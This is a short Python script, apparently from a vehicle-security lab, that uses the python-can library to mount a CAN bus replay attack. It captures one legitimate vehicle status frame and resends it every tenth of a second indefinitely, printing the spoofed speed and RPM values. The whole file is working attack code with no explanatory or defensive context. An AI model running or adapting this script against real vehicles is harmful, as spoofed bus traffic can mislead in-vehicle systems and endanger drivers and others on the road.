import can
import time

from config import CHANNEL, INTERFACE, VEHICLE_STATUS_ID

bus = can.interface.Bus(channel=CHANNEL, interface=INTERFACE)

captured_msg = None

print("Waiting to capture a legitimate frame...")

try:
    while captured_msg is None:
        msg = bus.recv(timeout=2.0)

        if msg is None:
            print("[REPLAY] No traffic yet, still waiting...")
            continue

        if msg.arbitration_id == VEHICLE_STATUS_ID:
            captured_msg = msg
            print("Captured frame:")
            print(captured_msg)

    print("\nStarting replay attack...\n")

    while True:
        bus.send(captured_msg)

        speed = captured_msg.data[0]
        rpm = captured_msg.data[1] | (captured_msg.data[2] << 8)

        print(f"Replaying Speed={speed} RPM={rpm}")

        time.sleep(0.1)
except KeyboardInterrupt:
    print("\nReplay attack stopped.")
finally:
    bus.shutdown()